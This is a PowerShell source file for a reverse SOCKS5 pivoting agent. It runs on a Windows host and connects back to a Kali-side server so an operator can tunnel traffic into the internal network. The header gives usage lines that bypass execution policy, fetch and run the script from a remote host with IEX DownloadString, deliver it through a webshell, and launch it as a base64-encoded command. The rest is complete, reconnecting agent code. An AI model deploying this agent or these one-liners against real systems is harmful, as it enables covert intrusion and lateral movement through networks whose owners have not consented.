<#
.SYNOPSIS
  pivot.ps1 - pure PowerShell reverse SOCKS5 agent (interoperates with pivot.py server)
  Author: @Alh1nai  (https://github.com/Alh1nai)

.DESCRIPTION
  No Python on the Windows pivot host? Use this instead. Same exact wire
  protocol as pivot.py, so you point it at the same server-side listener
  and it just works. No admin, no driver, no .NET download.

  USAGE (on the Windows pivot host):
      powershell -ep bypass -File pivot.ps1 -Server 10.10.14.5 -Port 9001

  OR paste via a webshell / cmd.exe:
      powershell -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.5:8000/pivot.ps1'); Start-Agent -Server 10.10.14.5 -Port 9001"

  OR base64-encoded one-liner (good if you only have a cmd.exe shell):
      $code = Get-Content pivot.ps1 -Raw
      [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
      powershell -ep bypass -enc <base64>

  Server side (Kali):
      python3 pivot.py server --port 9001 --socks-port 1080

  Then use proxychains / curl --socks5-hostname just like ligolo.
#>

param(
    [string]$Server,
    [int]$Port = 9001,
    [switch]$Verbose
)

$MAGIC = [byte[]]@(80, 86, 84, 49, 0)    # "PVT1\0"

$T_CONNECT    = 1
$T_CONNECT_OK = 2
$T_DATA       = 3
$T_CLOSE      = 4

$ATYP_IPV4   = 1
$ATYP_DOMAIN = 3
$ATYP_IPV6   = 4

$streams = @{}    # id -> [System.Net.Sockets.TcpClient]
$streamLocks = @{}
$sendLock = New-Object System.Threading.Lock

function Log($msg) {
    if ($Verbose) { Write-Error ("[pivot] " + $msg) }
}

function ReadAll($sock, $n) {
    $buf = New-Object byte[] $n
    $off = 0
    while ($off -lt $n) {
        try {
            $read = $sock.Receive($buf, $off, $n - $off, [System.Net.Sockets.SocketFlags]::None)
        } catch { return $null }
        if ($read -le 0) { return $null }
        $off += $read
    }
    return ,$buf
}

function SendFrame($sock, $ftype, $sid, $payload = $null) {
    if (-not $payload) { $payload = @() }
    $hdr = New-Object byte[] 9
    $hdr[0] = [byte]$ftype
    [Buffer]::BlockCopy([BitConverter]::GetBytes([uint32]$sid), 0, $hdr, 1, 4)
    [Array]::Reverse($hdr, 1, 4)
    [Buffer]::BlockCopy([BitConverter]::GetBytes([uint32]$payload.Length), 0, $hdr, 5, 4)
    [Array]::Reverse($hdr, 5, 4)
    try {
        [System.Threading.Monitor]::Enter($sendLock)
        $sock.Send($hdr, [System.Net.Sockets.SocketFlags]::None) | Out-Null
        if ($payload.Length -gt 0) {
            $sock.Send($payload, [System.Net.Sockets.SocketFlags]::None) | Out-Null
        }
        $true
    } catch {
        $false
    } finally {
        [System.Threading.Monitor]::Exit($sendLock)
    }
}

function ReadFrame($sock) {
    $hdr = ReadAll $sock 9
    if (-not $hdr) { return $null }
    $ftype = [int]$hdr[0]
    [Array]::Reverse($hdr, 1, 4)
    $sid = [BitConverter]::ToUInt32($hdr, 1)
    [Array]::Reverse($hdr, 5, 4)
    $plen = [BitConverter]::ToUInt32($hdr, 5)
    if ($plen -gt 64MB) { return $null }
    $payload = if ($plen -gt 0) { ,(ReadAll $sock $plen) } else { ,@() }
    if (-not $payload) { return $null }
    return @($ftype, $sid, $payload)
}

function UnpackAddr($payload) {
    $atyp = $payload[0]
    if ($atyp -eq $ATYP_IPV4) {
        $addr = [System.Net.IPAddress]::new([byte[]]$payload[1..4]).ToString()
        $off = 5
    } elseif ($atyp -eq $ATYP_IPV6) {
        $addr = [System.Net.IPAddress]::new([byte[]]$payload[1..16]).ToString()
        $off = 17
    } elseif ($atyp -eq $ATYP_DOMAIN) {
        $n = $payload[1]
        $addr = [Text.Encoding]::UTF8.GetString([byte[]]$payload[2..(2 + $n - 1)])
        $off = 2 + $n
    } else {
        return $null, 0
    }
    $portBytes = [byte[]]$payload[$off..($off + 1)]
    [Array]::Reverse($portBytes)
    $port = [BitConverter]::ToUInt16($portBytes, 0)
    return $addr, $port
}

function PumpFromTarget($sock, $agentSock, $sid) {
    $buf = New-Object byte[] 65536
    try {
        while ($true) {
            $read = $sock.Receive($buf, [System.Net.Sockets.SocketFlags]::None)
            if ($read -le 0) { break }
            $chunk = New-Object byte[] $read
            [Buffer]::BlockCopy($buf, 0, $chunk, 0, $read)
            if (-not (SendFrame $agentSock $T_DATA $sid $chunk)) { break }
        }
    } catch {}
    CloseStream $agentSock $sid
}

function CloseStream($agentSock, $sid, $notify = $true) {
    $sock = $null
    $lk = $null
    $global:streamsLock = if (-not $global:streamsLock) { New-Object System.Threading.Lock } else { $global:streamsLock }
    try {
        [System.Threading.Monitor]::Enter($global:streamsLock)
        if ($streams.ContainsKey($sid)) {
            $sock = $streams[$sid]
            $streams.Remove($sid) | Out-Null
        }
        if ($streamLocks.ContainsKey($sid)) {
            $lk = $streamLocks[$sid]
            $streamLocks.Remove($sid) | Out-Null
        }
    } finally {
        [System.Threading.Monitor]::Exit($global:streamsLock)
    }
    if ($sock) {
        try { $sock.Close() } catch {}
    }
    if ($notify -and $agentSock) {
        SendFrame $agentSock $T_CLOSE $sid | Out-Null
    }
}

function DoConnect($agentSock, $sid, $payload) {
    $addr, $port = UnpackAddr $payload
    if (-not $addr) {
        SendFrame $agentSock $T_CONNECT_OK $sid @(1) | Out-Null
        return
    }
    try {
        $client = New-Object System.Net.Sockets.TcpClient
        $client.NoDelay = $true
        $client.Connect($addr, $port)
        $sock = $client.Client
    } catch {
        Log "stream $sid -> ${addr}:$port failed: $_"
        SendFrame $agentSock $T_CONNECT_OK $sid @(1) | Out-Null
        return
    }
    $global:streamsLock = if (-not $global:streamsLock) { New-Object System.Threading.Lock } else { $global:streamsLock }
    try {
        [System.Threading.Monitor]::Enter($global:streamsLock)
        $streams[$sid] = $sock
        $streamLocks[$sid] = New-Object System.Threading.Lock
    } finally {
        [System.Threading.Monitor]::Exit($global:streamsLock)
    }
    SendFrame $agentSock $T_CONNECT_OK $sid @(0) | Out-Null
    Log "stream $sid -> ${addr}:$port"
    $null = [System.Threading.ThreadPool]::QueueUserWorkItem(
        [System.Threading.WaitCallback]{ param($unused) PumpFromTarget $sock $agentSock $sid }
    )
}

function WriteToLocal($sid, $data) {
    $sock = $null
    $lk = $null
    $global:streamsLock = if (-not $global:streamsLock) { New-Object System.Threading.Lock } else { $global:streamsLock }
    try {
        [System.Threading.Monitor]::Enter($global:streamsLock)
        if ($streams.ContainsKey($sid)) {
            $sock = $streams[$sid]
            $lk = $streamLocks[$sid]
        }
    } finally {
        [System.Threading.Monitor]::Exit($global:streamsLock)
    }
    if (-not $sock) { return }
    try {
        [System.Threading.Monitor]::Enter($lk)
        $sock.Send($data, [System.Net.Sockets.SocketFlags]::None) | Out-Null
    } catch {
        CloseStream $null $sid $false
    } finally {
        if ($lk) { [System.Threading.Monitor]::Exit($lk) }
    }
}

function Start-Agent([string]$Server, [int]$Port) {
    while ($true) {
        $agent = $null
        try {
            Log "connecting to ${Server}:$Port ..."
            $client = New-Object System.Net.Sockets.TcpClient
            $client.NoDelay = $true
            $client.Connect($Server, $Port)
            $agent = $client.Client
            $agent.Send($MAGIC, [System.Net.Sockets.SocketFlags]::None) | Out-Null
            Log "connected"

            while ($true) {
                $frame = ReadFrame $agent
                if (-not $frame) { break }
                $ftype = $frame[0]
                $sid = $frame[1]
                $payload = $frame[2]

                if ($ftype -eq $T_CONNECT) {
                    $null = [System.Threading.ThreadPool]::QueueUserWorkItem(
                        [System.Threading.WaitCallback]{ param($unused)
                            DoConnect $agent $sid $payload
                        }
                    )
                } elseif ($ftype -eq $T_DATA) {
                    WriteToLocal $sid $payload
                } elseif ($ftype -eq $T_CLOSE) {
                    CloseStream $agent $sid $false
                }
            }
        } catch {
            Log "disconnected: $_"
        }
        # teardown all
        foreach ($sid in @($streams.Keys)) {
            CloseStream $null $sid $false
        }
        if ($agent) { try { $agent.Close() } catch {} }
        Log "reconnecting in 5s ..."
        Start-Sleep -Seconds 5
    }
}

# If called with -Server / -Port (script-level params), run immediately.
# If dot-sourced, exposes Start-Agent for programmatic use.
if ($Server) {
    Start-Agent -Server $Server -Port $Port
}
